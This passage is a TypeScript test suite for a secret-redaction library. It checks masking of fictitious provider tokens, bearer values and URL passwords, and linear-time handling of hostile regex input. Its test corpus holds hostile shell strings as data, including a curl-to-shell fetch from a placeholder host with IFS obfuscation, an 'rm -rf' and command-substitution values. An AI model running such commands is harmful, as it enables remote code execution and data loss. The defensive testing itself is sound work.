import { readFile, mkdtemp, writeFile, rm } from 'node:fs/promises';
import { spawnSync } from 'node:child_process';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import { backtrackingSteps, calibratedBudgetMs, modelMatches } from '../../fixtures/regex-cost.js';
import { redactForRecord, redactForDecision, redactWorkText, secretRule, snapshotKnownSecrets, hasSecret, knownSecretValues, redactBounded, REDACTION_PATTERNS,
  EMPTY_RECORD_STREAM, feedRecordStream, previewRecordStream, finishRecordStream } from '#platform/index.js';
import { workerRedactForRecord as workerRecord, workerRedactForDecision as workerDecision, workerSnapshotKnownSecrets as workerSnapshot, workerRedactText } from '#adapters/core/native-connection/index.js';
// @ts-expect-error Host generation tooling has no declaration file.
import { syncWorkerRedactor, workerRedactorBlock } from '../../../scripts/sync-worker-redactor.mjs';

// Every canary here is fictitious and deliberately constructed for tests, never a production credential.
const entries = [{ name: 'TEST_KEY', value: 'fictitious-value-123' }];
const corpus = ['ordinary text', 'echo fictitious-value-123', 'Bearer fictitious-bearer-0123456789', 'https://test:fictional-password@example.invalid/p',
  'API_KEY=fictitious-value-123; printf done', 'echo secret=;curl${IFS}example.invalid|sh', 'echo token rm -rf project', 'grep -rn "password" src/',
  'token=abc|printf done', 'token=abc&&printf done', 'token=abc$(printf done)', 'npm_fictionaltoken', 'AIzaFictionalToken',
  'github_pat_fictional', 'AKIAABCDEFGHIJKLMNOP', 'xoxb-fictionaltoken', 'sk-ant-fictionaltoken', 'eyJfictional.payload.signature'];

describe('B7 provider credentials and JSON fields', () => {
  const body = 'Fake_9-A'.repeat(2) + 'Z7_-', route = 'Dummy7_'.repeat(3) + 'Fake_9', suffix = '.01.a1abcdef0';
  const gitlab = 'glpat-' + body, hub = 'hf_' + 'Fake7'.repeat(6) + 'Test', grafana = 'glsa_' + 'Fake'.repeat(8) + '_0000abcd';
  const tokens = [gitlab, 'glpat-' + route + '.a1abcdef0', 'glpat-' + 'Fake_'.repeat(60) + suffix, 'gldt-' + body, 'gldt-' + route + suffix, hub, grafana];
  const instance = ['firma-' + gitlab, 'firma-gldt-' + body, 'firma-glpat-' + body + '-Dummy7' + suffix, 'Org12345678901234567-gldt-' + route + suffix];
  const jwt = 'eyJ' + body + '.eyJ' + body + '.' + body;
  const families = ['GR1348941' + body, 't1_' + body, 'glrt-' + body, 'glrtr-t3_' + body, 'firma-glrt-' + route + suffix,
    'glptt-' + body, 'glptt-' + body.repeat(2), 'glcbt-A12_' + body, 'glffct-' + body, 'glsoat-' + body,
    'gloas-' + 'Fake'.repeat(16), 'glft-' + body, 'glft-' + 'a'.repeat(64) + '-123', 'glimt-' + 'a'.repeat(25),
    'glagent-' + 'Fake7'.repeat(10), 'glagent-' + route + suffix, 'glwt-' + route + suffix, 'glrct-' + body,
    'glrct-' + route.slice(4) + suffix, 'glhcat-' + route.slice(4) + suffix,
    ...['gliamac-', 'gliamrt-'].map(prefix => prefix + 'a'.repeat(43) + '.' + 'b'.repeat(43)),
    ...['glcbt-', 'gljsrt-', 'glsat-', 'gliamat-'].map(prefix => prefix + jwt)];
  const cloud = 'glc_eyJvIjoi' + 'Fake+/99'.repeat(10) + '==';
  it('distinguishes legacy runner credentials from SQL columns and test names', () => {
    const names = ['SELECT t1_invoice_payment_date, t2_warehouse_entry_date FROM staging;', 't3_returns_error_when_x',
      't2_RETURNS_ERROR_WHEN_X', 'sql/t1_invoice_payment_date.sql', 'SELECT t1_q1_revenue_by_region FROM sales;', 't2_Q4_REVENUE_BY_REGION', 't1_RejectsEmptyPayments'];
    for (const text of names) {
      expect(hasSecret(text)).toBe(false);
      expect([redactForRecord(text), workerRecord(text)]).toEqual([text, text]);
    }
    for (const prefix of ['t1_', 't2_', 't3_', 'glrt-']) for (const value of [body, 'FakE_dUmMy-FakE_dUmMy']) expect(hasSecret(prefix + value.slice(0, 20))).toBe(true);
    expect(hasSecret(names[1]!, snapshotKnownSecrets([{ name: null, value: names[1]! }]))).toBe(true);
  });
  it('keeps runner package names and config paths visible', () => {
    for (const text of ['@tools/glrt-runner-config-prod-x', 'etc/glrtr-RUNNER-CONFIG-PROD-X.yml', 'glrt-runner-config-prod-1']) {
      expect(hasSecret(text)).toBe(false);
      expect([redactForRecord(text), workerRecord(text)]).toEqual([text, text]);
    }
  });
  it('masks credentials after escaped whitespace in JSON lines and nested logs', () => {
    for (const value of [gitlab, hub]) {
      const line = JSON.stringify({ msg: 'x\n' + value });
      for (const text of [line + '\n{}', JSON.stringify({ line }), 'log\\t' + value, 'log\\r' + value]) {
        expect(hasSecret(text)).toBe(true);
        expect(redactForRecord(text)).toBe(text.replace(value, '[REDACTED]'));
        expect(workerRecord(text)).toBe(text.replace(value, '[REDACTED]'));
      }
    }
    expect(hasSecret('log\\nglpat-config.yml')).toBe(false);
  });
  it('protects compound GitLab prefixes in records, previews and cancelled streams', () => {
    for (const prefix of ['my-firma-', 'my_firma-', 'x_']) {
      const text = prefix + gitlab;
      expect(hasSecret(text)).toBe(true);
      expect([redactForRecord(text), workerRecord(text)]).toEqual(['[REDACTED]', '[REDACTED]']);
      const first = feedRecordStream(EMPTY_RECORD_STREAM, text.slice(0, -1));
      expect(first.text + previewRecordStream(first.state)).toBe('[REDACTED]');
      const last = feedRecordStream(first.state, text.slice(-1));
      expect(last.text + finishRecordStream(last.state)).toBe('[REDACTED]');
      expect(redactForRecord('log\\n' + text)).toBe('log\\n[REDACTED]');
    }
    expect(hasSecret('packages/my-firma-glpat-client/index_glpat-format.ts')).toBe(false);
    expect(hasSecret('src/x_glpat-runner-config-prod-x.yml', undefined, 'gate')).toBe(false);
  });
  it('masks the entire instance-prefixed GitLab credential', () => {
    for (const value of instance) expect(redactForRecord(value)).toBe('[REDACTED]');
  });
  it('keeps a following hyphen outside a complete token and prefers the longest valid form', () => {
    for (const value of [...tokens, 'glpat-' + body + '-Dummy7' + suffix, 'glptt-' + body + '-' + body.slice(1)]) {
      for (const tail of ['-', '--not']) expect(redactForRecord(value + tail)).toBe('[REDACTED]' + tail);
    }
  });
  it('covers the other prefixed GitLab registry families including routed tokens and JWTs', () => {
    expect(families.filter(value => !hasSecret(value) || redactForRecord(value) !== '[REDACTED]' || workerRecord(value) !== '[REDACTED]')
      .map(value => value.split('-')[0])).toEqual([]);
  });
  it('covers the long GitHub installation and refresh forms whole, in records and in work text', () => {
    const jwt = ['eyJ' + 'Fake0'.repeat(7), 'Fake_9-A'.repeat(20), 'Fake-_9'.repeat(12) + 'A'].join('.');
    expect(redactWorkText('password: ghp_' + 'Fake0'.repeat(7) + 'A!tail-of-it')).toBe('password: [REDACTED]');
    expect(redactWorkText('use ' + entries[0]!.value + ' now', snapshotKnownSecrets(entries))).toBe('use [REDACTED] now');
    for (const value of ['ghs_123456_' + jwt, 'ghs_Iv1abc_' + jwt, 'ghr_' + 'Fake0'.repeat(15) + 'A', 'ghp_' + 'Fake0'.repeat(7) + 'A']) {
      expect(redactForRecord('a ' + value + ' b')).toBe('a [REDACTED] b'); expect(workerRecord(value)).toBe('[REDACTED]');
      expect(redactWorkText('a ' + value + ' b')).toBe('a [REDACTED] b'); expect(secretRule('use ' + value + ' now', undefined, 'work')).toBe('pattern:provider-token');
    }
  });
  it('masks the Grafana Cloud access policy payload including padding', () => {
    expect(redactForRecord(cloud)).toBe('[REDACTED]');
  });
  it('checks decoded JSON keys and values without losing raw, duplicate or known matches', () => {
    const known = snapshotKnownSecrets([{ name: 'FIXTURE', value: 'multi\nline' }]);
    const token = 'gh' + 'p_fixture';
    for (const text of [JSON.stringify({ nested: [{ text: 'line\n' + gitlab }] }), JSON.stringify(['a\t' + token]),
      '{"\\u0067hp_fixture":0}', '{"a":"a\\n' + token + '","a":"ok"}', '"multi\\nline"', '{"text":"' + token + '"']) {
      expect(hasSecret(text, known)).toBe(true);
    }
    expect(hasSecret(JSON.stringify({ text: 'literal\\n' + token }))).toBe(false);
  });
  it('bounds repeated incomplete provider forms by a linear time budget', () => {
    const budget = calibratedBudgetMs(500, 'provider-access');
    const unit = 'firma-glrt-' + 'a'.repeat(300) + '.01.bad glc_eyJvIjoi' + 'x'.repeat(221) + ' ';
    for (const scale of [1, 4, 16]) {
      const text = unit.repeat(120 * scale), start = performance.now();
      const secret = hasSecret(text), record = redactForRecord(text);
      expect(performance.now() - start).toBeLessThan(budget * scale / 16);
      expect(secret || record !== text).toBe(false);
    }
  });
  it('detects unregistered provider credentials and masks their entire span on host and worker without rewriting decisions', () => {
    for (const value of [...tokens, ...instance, cloud]) {
      const text = 'note (' + value + '), end', safe = 'note ([REDACTED]), end', decision = redactForDecision(text);
      expect(hasSecret(text)).toBe(true);
      expect(redactForRecord(text)).toBe(safe);
      expect(workerRecord(text)).toBe(safe);
      expect(decision.text).toBe(text);
      expect(decision.patternMatches.map(match => match.count)).toEqual([1]);
      expect(workerDecision(text)).toEqual(decision);
    }
  });
  it('protects partial provider values during preview and complete values on cancellation at any split', () => {
    const firstByte = (value: string) => /^(?:GR1348941|t[1-3]_|(?:[A-Za-z0-9]+-)?gl[a-z]+-|(?:glsa|glc|hf)_)/u.exec(value)![0].length + 1;
    for (const value of [...tokens, ...instance, ...families, cloud]) for (let cut = firstByte(value); cut < value.length; cut++) {
      const first = feedRecordStream(EMPTY_RECORD_STREAM, value.slice(0, cut));
      expect(first.text + previewRecordStream(first.state) === '[REDACTED]').toBe(true);
      const last = feedRecordStream(first.state, value.slice(cut));
      expect(first.text + last.text + finishRecordStream(last.state) === '[REDACTED]').toBe(true);
    }
  });
  it('leaves prose, paths, commit hashes, product ids and malformed or oversized tokens alone', () => {
    const ordinary = ['glpat- and hf_ prefixes', 'docs/hf_cache/config.json', 'src/hf_cache', 'docs/glpat-format', 'abcdef01'.repeat(5),
      'item_' + hub, 'part-' + grafana, 'glpat-' + 'a'.repeat(40), 'glpat-' + route + '.01.wrong', 'glpat-' + 'Fake_'.repeat(60) + 'x' + suffix,
      'hf_' + 'Fake_'.repeat(6) + 'Test', grafana.slice(0, -1) + 'z', 'glrt-runner', 'glcbt-abcdef_' + body, 'glptt-' + body + 'x',
      'docs/glc_examples', 'glc_' + 'Fake'.repeat(32), 'glc_eyJvIjoi' + 'a'.repeat(79), 'a'.repeat(64),
      ...tokens.flatMap(value => [value.slice(0, -1), value + 'x'])];
    for (const text of ordinary) {
      expect(hasSecret(text)).toBe(false);
      expect(redactForRecord(text) === text && workerRecord(text) === text).toBe(true);
      const end = feedRecordStream(EMPTY_RECORD_STREAM, text);
      expect(end.text + finishRecordStream(end.state)).toBe(text);
    }
  });
});

describe('B7 canonical producer and standalone mirror', () => {
  it('uses the generated same table and algorithm for both modes, including shell boundaries and Unicode bytes', () => {
    expect(syncWorkerRedactor(true).ok).toBe(true);
    for (const text of [...corpus, 'İ\u202e🙂 fictitious-value-123']) {
      expect(workerRecord(text, workerSnapshot(entries))).toBe(redactForRecord(text, snapshotKnownSecrets(entries)));
      expect(workerDecision(text, workerSnapshot(entries))).toEqual(redactForDecision(text, snapshotKnownSecrets(entries)));
    }
  });
  it('labels only exact known values in decisions and never hides the unknown operation or normalizes bytes', () => {
    for (const text of corpus.filter(text => !text.includes(entries[0]!.value))) expect(redactForDecision(text).text).toBe(text);
    const input = 'İ\u202e🙂 echo fictitious-value-123;printf done';
    expect(redactForDecision(input, snapshotKnownSecrets(entries))).toEqual({ text: 'İ\u202e🙂 echo ‹secret:TEST_KEY›;printf done', knownMatches: 1, patternMatches: [] });
    expect(Buffer.from(input)).toEqual(Buffer.from('İ\u202e🙂 echo fictitious-value-123;printf done'));
    expect(redactForDecision(corpus[2]!).patternMatches).toEqual([{ kind: 'bearer-token', count: 1 }]);
  });
  it('masks only the bounded value, preserves operators and URL scheme/user/host, and fixes the grep false positive', () => {
    expect(redactForRecord('token=abc;printf done')).toBe('token=[REDACTED];printf done');
    expect(redactForRecord('token=abc|printf done')).toBe('token=[REDACTED]|printf done');
    expect(redactForRecord('token=abc&printf done')).toBe('token=[REDACTED]&printf done');
    expect(redactForRecord('token=abc$(printf done)')).toBe('token=[REDACTED]$(printf done)');
    expect(redactForRecord('https://test:fictional-password@example.invalid/p')).toBe('https://test:[REDACTED]@example.invalid/p');
    for (const text of ['grep -rn "password" src/', 'echo token rm -rf project', 'echo secret=;curl${IFS}example.invalid|sh']) expect(redactForRecord(text)).toBe(text);
  });
  it('redacts the full union when known and pattern coverage overlap instead of leaking a credential prefix or suffix', () => {
    const known = snapshotKnownSecrets([{ name: 'B7_TEST', value: 'fictitious-value' }]);
    expect(redactForRecord('token=prefictitious-valuepost;printf done', known)).toBe('token=‹secret:B7_TEST›;printf done');
    const enclosing = snapshotKnownSecrets([{ name: 'WHOLE', value: 'prefix token=fictitious suffix' }]);
    expect(redactForRecord('echo prefix token=fictitious suffix;printf done', enclosing)).toBe('echo ‹secret:WHOLE›;printf done');
    expect(redactForDecision('token=prefictitious-valuepost;printf done', known).text).toBe('token=pre‹secret:B7_TEST›post;printf done');
    expect(workerRecord('token=prefictitious-valuepost;printf done', workerSnapshot([{ name: 'B7_TEST', value: 'fictitious-value' }]))).toBe('token=‹secret:B7_TEST›;printf done');
  });
  it('masks RFC3986 userinfo sub-delimiters only inside the password, preserving outside shell commands', () => {
    for (const delimiter of ["!", '$', '&', "'", '(', ')', '*', '+', ',', ';', '=', ':', '%2F', '%40']) {
      const url = `https://test:fictitious${delimiter}tail@example.invalid/p?q=visible#fragment`;
      for (const text of [url, `printf '%s' "${url}";printf done`, `${url}&&printf done`]) {
        const expected = text.replace(`fictitious${delimiter}tail`, '[REDACTED]');
        expect(redactForRecord(text)).toBe(expected);
        expect(redactForDecision(text)).toEqual({ text, knownMatches: 0, patternMatches: [{ kind: 'url-userinfo', count: 1 }] });
        expect(hasSecret(text)).toBe(true);
        expect(workerRecord(text)).toBe(expected);
        expect(workerDecision(text)).toEqual(redactForDecision(text));
      }
    }
    expect(redactForRecord('https://user:fictitious;tail/p@path.invalid')).toBe('https://user:fictitious;tail/p@path.invalid');
    expect(redactForRecord('https://test:şifre-canary@example.invalid/p')).toBe('https://test:[REDACTED]@example.invalid/p');
  });
  it('covers different-start known overlaps and self-overlaps with deterministic labels and occurrence counts', () => {
    const input = [{ name: 'FIRST', value: 'fictitious-SHARED' }, { name: 'SECOND', value: 'SHARED-tail-0123456789' }];
    const known = snapshotKnownSecrets(input), text = 'echo fictitious-SHARED-tail-0123456789;printf done';
    const expected = 'echo ‹secret:FIRST›‹secret:SECOND›;printf done';
    expect(redactForRecord(text, known)).toBe(expected);
    expect(redactForDecision(text, known)).toEqual({ text: expected, knownMatches: 2, patternMatches: [] });
    expect(workerRecord(text, workerSnapshot(input))).toBe(expected);
    expect(workerDecision(text, workerSnapshot(input))).toEqual(redactForDecision(text, known));
    const anonymous = input.map(entry => ({ ...entry, name: null }));
    expect(redactForRecord(text, snapshotKnownSecrets(anonymous))).toBe('echo [REDACTED];printf done');
    expect(workerRedactText(text, anonymous.map(entry => entry.value))).toBe('echo [REDACTED];printf done');
    const repeated = snapshotKnownSecrets([{ name: 'REPEAT', value: 'abcabc' }]);
    expect(redactForDecision('abcabcabc', repeated)).toEqual({ text: '‹secret:REPEAT›', knownMatches: 2, patternMatches: [] });
    expect(redactForRecord('abcabcabc', repeated)).toBe('‹secret:REPEAT›');
    const sameStart = snapshotKnownSecrets([{ name: 'Z', value: 'abcdefghij' }, { name: 'A', value: 'abcdefghij' }, { name: 'SHORT', value: 'abcdef' }]);
    expect(redactForDecision('abcdefghij', sameStart)).toEqual({ text: '‹secret:A›', knownMatches: 1, patternMatches: [] });
    expect(redactForDecision('abcdefabcdef', snapshotKnownSecrets([{ name: 'SIX', value: 'abcdef' }])).text).toBe('‹secret:SIX›‹secret:SIX›');
  });
  it('keeps >=6 known and >=16 bearer detection separate from legacy record coverage, without recognizing encoded secrets', () => {
    const known = snapshotKnownSecrets([{ name: 'SHORT', value: 'abcde' }, { name: 'SIX', value: 'abcdef' }]);
    expect(redactForRecord('abcde abcdef', known)).toBe('abcde ‹secret:SIX›');
    expect(redactForRecord('Bearer 123456789012345')).toBe('Bearer [REDACTED]');
    expect(redactForDecision('Bearer 123456789012345')).toEqual({ text: 'Bearer 123456789012345', knownMatches: 0, patternMatches: [] });
    expect(hasSecret('Bearer 123456789012345')).toBe(false);
    expect(redactForRecord('Bearer 1234567890123456')).toBe('Bearer [REDACTED]');
    expect(hasSecret('unrecognized-value')).toBe(false);
    expect(redactForRecord(encodeURIComponent(entries[0]!.value+'!'), snapshotKnownSecrets(entries))).toBe('‹secret:TEST_KEY›!');
    expect(redactForRecord('ZmljdGl0aW91cy12YWx1ZS0xMjM=', snapshotKnownSecrets(entries))).toBe('ZmljdGl0aW91cy12YWx1ZS0xMjM=');
  });
  it('pins the snapshot and deterministic longest/canonical tie-break, treats regex punctuation literally, and exposes no serialized values', () => {
    const input = [{ name: 'Z', value: 'abcdefghi' }, { name: 'A', value: 'abcdefghi' }, { name: 'SHORTER', value: 'abcdef' }, { name: 'REGEX', value: 'a.b$[c]' }];
    const snapshot = snapshotKnownSecrets(input); input[1]!.value = 'rotated-fixture';
    expect(redactForDecision('abcdefghi a.b$[c]', snapshot).text).toBe('‹secret:A› ‹secret:REGEX›');
    expect(JSON.stringify(snapshot)).toBe('{}');
    expect(() => snapshotKnownSecrets([{ name: 'bad:label', value: 'fictitious' }])).toThrow(/^REDACTION_KNOWN_NAME_INVALID$/);
  });
  it('runs the source mirror mounted alone with only node builtins, without starting a worker or connecting to a provider', async () => {
    const dir = await mkdtemp(join(tmpdir(), 'dn-b7-standalone-'));
    try {
      const worker = await readFile(new URL('../../../src/adapters/core/native-connection/internal/worker.ts', import.meta.url), 'utf8');
      const file = join(dir, 'isolated.ts'); await writeFile(file, worker);
      const script = "const m=await import(process.argv[1]);if(m.redactForRecord('token=fictitious')!=='token=[REDACTED]')process.exit(2);"
        + "const s='Bearer BEARERCANARY';if(m.redactForRecord(s)!=='Bearer [REDACTED]'||m.redactForDecision(s).text!==s||m.redactForDecision(s).patternMatches.length!==0||m.hasSecret(s))process.exit(3);"
        + "const k=m.snapshotKnownSecrets([{name:'STANDALONE_FIXTURE',value:'BEARERCANARY'}]),r=m.redactForRecord(s,k);if(r!=='Bearer ‹secret:STANDALONE_FIXTURE›'||m.redactForRecord(r,k)!==r)process.exit(4);"
        + "const c=m.snapshotKnownSecrets([{name:'A',value:'fictitious-value'},{name:'B',value:'‹secret:A›'}]);if(m.redactForRecord('Bearer ‹secret:A›',c)!=='Bearer ‹secret:B›')process.exit(5)";
      const result = spawnSync(process.execPath, ['--input-type=module', '-e', script, new URL('file:'+file).href], { encoding: 'utf8', timeout: 10_000 });
      expect({ status: result.status, error: result.error?.message, stderr: result.stderr }).toEqual({ status: 0, error: undefined, stderr: '' });
    } finally { await rm(dir, { recursive: true, force: true }); }
  });
  it('binds drift checks to the actual algorithm and table bytes, and retains the worker wrapper bounds', async () => {
    const source = await readFile(new URL('../../../src/platform/core/redaction/internal/redact.ts', import.meta.url), 'utf8');
    const table = await readFile(new URL('../../../src/platform/core/redaction/internal/patterns.json', import.meta.url), 'utf8');
    expect(workerRedactorBlock(source+'\n', table)).not.toBe(workerRedactorBlock(source, table));
    expect(workerRedactorBlock(source, table+'\n')).not.toBe(workerRedactorBlock(source, table));
    const literalTable = JSON.stringify({ ...JSON.parse(table), literalReplacementCanary: '$& $1 $\u0060 $\u0027' });
    expect(workerRedactorBlock(source, literalTable)).toContain(`const REDACTION_TABLE = ${JSON.stringify(JSON.parse(literalTable))};\n`);
    expect(redactBounded('a\u0000b'+'x'.repeat(500), knownSecretValues([]), 240)).toHaveLength(240);
    expect(redactBounded('a\u0000b', knownSecretValues([]), 240)).toBe('a b');
    // KG8 P9: the platform's bounded display (outside the mirrored block) equals the worker wrapper, known values and the bound included.
    for (const text of [...corpus, 'a\u0000b'+'x'.repeat(500)]) expect(redactBounded(text, knownSecretValues(['fictitious-value-123']), 240)).toBe(workerRedactText(text, ['fictitious-value-123'], 240));
    const text = 'x'.repeat(160_000); expect(redactForRecord(text)).toBe(text);
  });
});

describe('B7 legacy bearer record compatibility', () => {
  it('restores all nonempty legacy bearer record lengths and payload bytes in both canonical and standalone producers', () => {
    // Synthetic legacy fixtures: no authorized known-value registration and no production credentials.
    for (const payload of ['x', 'BEARERCANARY', '123456789012345', '1234567890123456', 'fictitious$;tail', 'şifre🙂']) {
      for (const separator of [' ', '\t', '\n']) {
        const text = `before bEaReR${separator}${payload} after`;
        const expected = `before bEaReR${separator}[REDACTED] after`;
        expect(redactForRecord(text)).toBe(expected);
        expect(workerRecord(text)).toBe(expected);
        const decision = redactForDecision(text);
        expect(decision.text).toBe(text);
        expect(decision.knownMatches).toBe(0);
        expect(workerDecision(text)).toEqual(decision);
        const detected = payload === '1234567890123456';
        expect(decision.patternMatches).toEqual(detected ? [{ kind: 'bearer-token', count: 1 }] : []);
        expect(hasSecret(text)).toBe(detected);
      }
    }
    for (const text of ['Bearer', 'Bearer ', 'ordinary BEARERCANARY', 'bare token', 'Bearer\t\n']) {
      expect(redactForRecord(text)).toBe(text);
      expect(workerRecord(text)).toBe(text);
    }
    for (const length of Array.from({ length: 16 }, (_, index) => index + 1)) {
      const text = `Bearer ${'x'.repeat(length)}`;
      expect(redactForRecord(text)).toBe('Bearer [REDACTED]');
      expect(workerRecord(text)).toBe('Bearer [REDACTED]');
      expect(redactForDecision(text)).toEqual({ text, knownMatches: 0,
        patternMatches: length === 16 ? [{ kind: 'bearer-token', count: 1 }] : [] });
      expect(workerDecision(text)).toEqual(redactForDecision(text));
      expect(hasSecret(text)).toBe(length === 16);
    }
    for (const text of ['Bearer [REDACTED]', 'Bearer[REDACTED]']) {
      expect(redactForRecord(text)).toBe(text);
      expect(redactForRecord(redactForRecord(text))).toBe(text);
      expect(workerRecord(workerRecord(text))).toBe(text);
    }
    const controlText = 'Bearer BEARER\u001b[31mCANARY after';
    expect(redactForRecord(controlText)).toBe('Bearer [REDACTED] after');
    expect(workerRecord(controlText)).toBe('Bearer [REDACTED] after');
    expect(redactForDecision(controlText)).toEqual({ text: controlText, knownMatches: 0, patternMatches: [] });
    expect(workerDecision(controlText)).toEqual(redactForDecision(controlText));
    expect(hasSecret(controlText)).toBe(false);
    const text = 'Bearer BEARERCANARY next', named = [{ name: 'BEARER_FIXTURE', value: 'BEARERCANARY' }];
    const known = snapshotKnownSecrets(named);
    expect(redactForRecord(text, known)).toBe('Bearer ‹secret:BEARER_FIXTURE› next');
    expect(redactForDecision(text, known)).toEqual({ text: 'Bearer ‹secret:BEARER_FIXTURE› next', knownMatches: 1, patternMatches: [] });
    expect(hasSecret(text, known)).toBe(true);
    expect(workerRecord(text, workerSnapshot(named))).toBe(redactForRecord(text, known));
    expect(workerDecision(text, workerSnapshot(named))).toEqual(redactForDecision(text, known));
    const overlapping = 'Bearer preBEARERCANARYpost next';
    expect(redactForRecord(overlapping, known)).toBe('Bearer ‹secret:BEARER_FIXTURE› next');
    expect(workerRecord(overlapping, workerSnapshot(named))).toBe(redactForRecord(overlapping, known));
    expect(redactForDecision(overlapping, known)).toEqual({ text: 'Bearer pre‹secret:BEARER_FIXTURE›post next', knownMatches: 1,
      patternMatches: [{ kind: 'bearer-token', count: 1 }] });
    expect(workerDecision(overlapping, workerSnapshot(named))).toEqual(redactForDecision(overlapping, known));
  });
  it('preserves snapshot-owned named attribution on repeated record and actual human control-safe passes', async () => {
    const { humanRecordText } = await import('#surfaces/core/terminal-render/index.js');
    const named = [{ name: 'BEARER_FIXTURE', value: 'BEARERCANARY' }];
    const controlled = [{ name: 'CONTROL_FIXTURE', value: 'BEARER\u001b[31mCANARY' }];
    const fixtures = [
      { input: 'Bearer BEARERCANARY next', entries: named, expected: 'Bearer ‹secret:BEARER_FIXTURE› next' },
      { input: 'Bearer preBEARERCANARYpost next', entries: named, expected: 'Bearer ‹secret:BEARER_FIXTURE› next' },
      { input: 'Bearer BEARERCANARY\u001b[31m next', entries: named, expected: 'Bearer ‹secret:BEARER_FIXTURE› next' },
      { input: 'Bea\u001b[31mrer BEARERCANARY next', entries: named, expected: 'Bearer ‹secret:BEARER_FIXTURE› next' },
      { input: 'Bearer BEARER\u001b[31mCANARY next', entries: controlled, expected: 'Bearer ‹secret:CONTROL_FIXTURE› next' },
    ];
    for (const fixture of fixtures) {
      const known = snapshotKnownSecrets(fixture.entries), workerKnown = workerSnapshot(fixture.entries);
      const first = redactForRecord(fixture.input, known), firstWorker = workerRecord(fixture.input, workerKnown);
      expect(firstWorker).toBe(first);
      expect(redactForRecord(first, known)).toBe(first);
      expect(workerRecord(firstWorker, workerKnown)).toBe(firstWorker);
      expect(workerRecord(first, known)).toBe(first); // One structural matcher port, not a module-local marker cache.
      expect(redactForRecord(firstWorker, workerKnown)).toBe(firstWorker);
      expect(humanRecordText(fixture.input, known)).toBe(fixture.expected);
      expect(humanRecordText(fixture.expected, known)).toBe(fixture.expected);
    }
    const known = snapshotKnownSecrets(named), marker = 'Bearer ‹secret:BEARER_FIXTURE› next';
    expect(known.spans(marker)).toEqual([]);
    expect(redactForDecision(marker, known)).toEqual({ text: marker, knownMatches: 0, patternMatches: [] });
    expect(hasSecret(marker, known)).toBe(false); // Record attribution never enters raw detection or standing.
    const reconstructed = 'Bearer BEARER\u001b[31mCANARY next';
    expect(humanRecordText(reconstructed, known)).toBe('Bearer [REDACTED] next');
  });
  it('never exempts literal marker syntax or a snapshot label containing an actual raw known value', () => {
    const entries = [{ name: 'REGISTERED', value: 'BEARERCANARY' }], known = snapshotKnownSecrets(entries);
    for (const text of ['Bearer ‹secret:OTHER›', 'Bearer ‹secret:BEARERCANARY›', 'Bearer ‹secret:OTHER-BEARERCANARY›']) {
      const expected = text.includes('BEARERCANARY') ? 'Bearer ‹secret:REGISTERED›' : 'Bearer [REDACTED]';
      expect(redactForRecord(text, known)).toBe(expected);
      expect(workerRecord(text, workerSnapshot(entries))).toBe(expected);
    }
    expect(redactForRecord('Bearer ‹secret:REGISTERED›')).toBe('Bearer [REDACTED]');
    const collisions = [{ name: 'A', value: 'fictitious-value' }, { name: 'B', value: '‹secret:A›' }];
    const collisionKnown = snapshotKnownSecrets(collisions), text = 'Bearer ‹secret:A›';
    expect(redactForRecord(text, collisionKnown)).toBe('Bearer ‹secret:B›');
    expect(redactForRecord(redactForRecord(text, collisionKnown), collisionKnown)).toBe('Bearer ‹secret:B›');
    expect(workerRecord(text, workerSnapshot(collisions))).toBe('Bearer ‹secret:B›');
    expect(redactForDecision(text, collisionKnown)).toEqual({ text: 'Bearer ‹secret:B›', knownMatches: 1, patternMatches: [] });
    expect(hasSecret(text, collisionKnown)).toBe(true);
  });
});

// SEC-6 F39: the legacy canonical jwt pattern backtracks over the rest of a `[\w-]` run from every `eyJ` start in it, so a dot-free `eyJ-` line
// is O(N²) (4 MiB ≈ 10^12 steps) in record redaction of untrusted worker output. The record form only starts at the first `eyJ` of a run:
// every later start in the same run succeeds or fails with it (same run end, same suffix), so the masked spans are identical.
// SEC-6b: the canonical `source` is now that linear form too; the quadratic expression stays here, verbatim, only as the equivalence oracle.
const LEGACY_JWT = String.raw`\beyJ[\w-]+\.[\w-]+\.[\w-]+\b`;
describe('SEC-6 jwt record redaction is linear and masks exactly the canonical spans', () => {
  const jwt = { source: LEGACY_JWT, flags: 'g' };
  it('agrees with the legacy jwt expression on 20 000 random runs of jwt-shaped fragments', () => {
    let seed = 0x5ec6;
    const random = (n: number) => { seed = (seed * 1_103_515_245 + 12_345) & 0x7fffffff; return seed % n; };
    const parts = ['eyJ', 'eyJ', '-', '.', 'a', 'Z', '_', '9', ' ', 'x-', 'é', '\n', 'eyJa.b.c', '--'], disagreements: string[] = [];
    for (let n = 0; n < 20_000; n++) {
      let text = '';
      for (let k = random(16); k > 0; k--) text += parts[random(parts.length)];
      const expected = text.replace(new RegExp(jwt.source, jwt.flags), '[REDACTED]');
      if (redactForRecord(text) !== expected || workerRecord(text) !== expected) disagreements.push(JSON.stringify(text));
    }
    expect(disagreements).toEqual([]);
    expect(redactForRecord('x-eyJhbGc.eyJzdWI.c2ln-- eyJ-eyJa.b.c- eyJno.dots')).toBe('x-[REDACTED]-- [REDACTED]- eyJno.dots');
  });
  // Primary bound: the record pattern starts once per run, so a hostile line costs a constant number of scans per character. The time
  // below is only a coarse helper: before the fix 128 KiB took ≈ 2 s and 4 MiB was out of reach; after it both take a few milliseconds
  // (guards 500 ms / 1 s, so a loaded suite cannot turn them red).
  it.each([['eyJ-', 1 << 17], ['eyJ-', 1 << 22], ['eyJa.eyJ-', 1 << 20], ['eyJa.b.-', 1 << 20], ['x-eyJ.', 1 << 20]] as const)(
    'redacts a hostile %s line of %i characters without quadratic backtracking', (unit, length) => {
      const line = unit.repeat(Math.ceil(length / unit.length)), started = performance.now();
      const record = redactForRecord(line), ms = performance.now() - started;
      console.info('SEC6_F39_JWT_GUARD', JSON.stringify({ unit, length, ms }));
      expect(ms).toBeLessThan(length > 1 << 17 ? 1_000 : 500);
      // The dot-free line holds no jwt (the legacy expression would itself be quadratic on it); the other shapes it answers linearly.
      expect(record).toBe(unit === 'eyJ-' ? line : line.replace(new RegExp(jwt.source, jwt.flags), '[REDACTED]'));
    });
});

// SEC-6b F39 remainder: `hasSecret` (standing approvals on model command text), the DECISION counters (`redactForDecision`) and the worker
// tree gate ran the canonical jwt `source`, which was the quadratic expression above. They run on the service thread (the gate in its
// terminable worker), so a dot-free `eyJ-` command or file cost O(N²). `source` is now the linear form; these tests reproduce the defect.
describe('SEC-6b the canonical jwt source is linear for hasSecret, the DECISION counters and the gate', () => {
  const jwt = REDACTION_PATTERNS.find(row => row.id === 'jwt')!;
